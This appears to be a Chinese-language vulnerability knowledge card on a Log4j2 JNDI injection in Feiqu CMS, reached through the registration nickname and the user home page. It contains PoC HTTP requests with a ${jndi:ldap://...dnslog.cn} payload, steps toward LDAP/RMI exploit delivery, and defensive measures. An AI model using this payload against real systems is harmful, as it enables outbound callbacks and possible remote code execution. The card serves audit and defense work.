---
id: web-java-deserialization-jndi-feiqu-cms-nickname-log4j2-jndi
title: 飞趣CMS 注册昵称与个人主页昵称进入 logger.info 触发 Log4j2 JNDI 注入（DNSLOG 回显）
type: scenario
domain: web
path: web/java/deserialization/jndi
technique: feiqu-cms-nickname-log4j2-jndi-lookup
aliases:
- 飞趣CMS Log4j2
- 昵称 JNDI 注入
- UserController registerDo logger
- /u/{uid}/home 注入
- FqUser nickname
- DNSLOG Log4j 回显
- 注册昵称 ${jndi}
tags:
- java
- log4j2
- jndi
- log4shell
- dnslog
- code-audit
- feiqu-cms
- cms
- injection-point
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V820
  verified_at: '2026-11-15T15:57:07+08:00'
  notes: 已对照原文全文与 21 张图核对：registerDo 第 435 行在校验前 logger.info("registerDo:用户详情：{}", user.toString())（图10）、注册昵称字段注入后 DNSLOG 5efjj5 回显（图11-12）、home 第 944 行 logger.info 昵称（图5/6/7）、/u/12/home 访问后 hn6rnt DNSLOG 回显（图8）、log4j 独立测试 DNS 记录（图3-4）均吻合；CC5 链分析到 deserializeObject(String path) 唯一 readObject 后原文自述失败（图20-21），卡片如实记录为失败尝试。原文未给飞趣CMS与 log4j 版本，仅验证到 DNS 回显，卡片不声称 RCE，confidence medium 合理；不设 affected_versions。dedup 与通用 log4j2-login-rce 及 Symphony 卡相比产品/入口不同，非重复；dup-scan 无本卡 pair。
---

## 一句话结论

飞趣CMS 有两处用户可控昵称进入 Log4j2 日志：注册接口 `UserController.registerDo` 用 `logger.info("registerDo:用户详情：{}", user.toString())` 记录整个用户对象，个人主页 `UserController.home` 用 `logger.info("用户：{}登进我的小窝", user.getNickname())` 记录昵称；在注册昵称中填入 `${jndi:ldap://<dnslog>}` 后，注册请求本身或访问 `/u/{uid}/home` 都会触发 JNDI Lookup，可在 DNSLOG 收到回显。

## 原理

- **Log4j2 消息 Lookup**：存在漏洞的 Log4j2 在记录日志时会对消息做 `${...}` Lookup 求值，`jndi` lookup 会按名称访问 JNDI 资源（LDAP/RMI/DNS 等）。即使日志采用 `{}` 占位符，参数在格式化进最终消息后同样会参与求值。
- **注入点一（注册即触发）**：`registerDo` 在参数校验前就执行 `logger.info("registerDo:用户详情：{}", user.toString())`，`FqUser.toString()` 包含 `nickname` 字段。攻击者把 payload 作为昵称提交，注册请求到达时即写入日志并触发 Lookup。
- **注入点二（访问主页触发）**：`home` 方法（`@GetMapping("/{uid}/home")`，实际路径 `/u/{uid}/home`）在用户已登录时执行 `logger.info("用户：{}登进我的小窝", user.getNickname())`，昵称来自数据库中的注册数据；只要该用户被访问或自己访问主页，就会再次触发 Lookup，说明 payload 持久化在用户资料中。
- **为什么用 DNSLOG 验证**：JNDI 注入的首个可观测效果是目标 JVM 主动解析攻击者指定的域名。把域名换成本人 DNSLOG 子域，注册或访问主页后 DNSLOG 出现解析记录，即证明 Lookup 被执行；是否进一步 RCE 取决于 JDK 版本与 `trustURLCodebase` 等条件（原文未给 log4j 版本，仅验证到 DNS 回显）。
- **背景排查**：同一系统的 fastjson `JSON.parseObject` 无可控点，Redis 读取点的既有分析无利用点，因此 Log4j2 日志成为更直接的注入面。

## 触发条件

- 目标使用存在 JNDI Lookup 漏洞的 Log4j2 版本（是否命中 CVE-2021-44228 取决于实际组件版本），且日志级别会记录 INFO。
- 系统开放注册，昵称字段可写入任意字符串并持久化。
- 目标可向攻击者 DNS/LDAP 服务发起出站请求（DNS 出站一般不受限）。
- 若目标是高版本 JDK 且禁止远程 codebase，注入仍可验证（DNS 回显），但完整 RCE 需改用本地 gadget 或其他利用方式。

## 利用步骤

1. 打开注册页，邮箱等字段正常填写，昵称填入 `${jndi:ldap://<随机子域>.dnslog.cn}`，提交注册。
2. 观察 DNSLOG：注册接口的 `registerDo` 日志会立即触发一次解析记录。
3. 注册成功后访问 `/u/{uid}/home`（uid 为注册用户 id），`home` 中的昵称日志再次触发 Lookup，DNSLOG 再出现记录。
4. 获取到 DNS 回显后，可按目标 JDK 条件搭建 LDAP/RMI 服务投递利用链，或继续以 OOB 方式探测内网可达性。

## PoC

```http
POST /u/register HTTP/1.1
Host: target:8080
Content-Type: application/x-www-form-urlencoded

username=attacker@example.com&password=Passw0rd!&nickname=${jndi:ldap://xxxx.dnslog.cn}&city=未知
```

```http
GET /u/12/home HTTP/1.1
Host: target:8080
Cookie: <已登录会话>
```

两处请求后检查 DNSLOG 是否出现 `xxxx.dnslog.cn` 的解析记录。

## 变体与关联

- 与「Log4j2 登录参数触发 JNDI 注入并反弹 Shell」是同一底层机制：该卡是通用登录参数注入并打通反弹 Shell，本卡是飞趣CMS 注册昵称与个人主页两个具体注入点，只验证到 DNS 回显。
- 与「Symphony 文章类型参数触发 Log4j2 JNDI RCE」同属代码审计定位产品级注入点，产品与参数不同。
- 原文尝试 CommonsCollections5 链（BadAttributeValueExpException → TiedMapEntry → LazyMap → ChainedTransformer），但全项目只找到一处文件反序列化 `deserializeObject(String path)`，无外部可控的 readObject 入口，链未打通，属失败尝试。
- 同一系统内 fastjson 反序列化与 Redis 取值点均未发现可控输入；SQL 注入点参数不可控。

## 检测与防御

- 升级 Log4j2 到修复版本，移除 JNDI Lookup（`log4j2.formatMsgNoLookups=true`、删除 JndiLookup 类）并做组件版本排查。
- WAF/网关拦截请求中的 `${jndi:`、`${lower:j` 等混淆形式；对用户资料字段做输入校验与转义。
- 限制应用服务器出站 DNS/LDAP/RMI 流量，只允许必要域名；对异常 JNDI 出站做告警。
- 审计所有把用户可控字段传入日志的代码路径，尤其是注册、个人资料、搜索与错误信息。
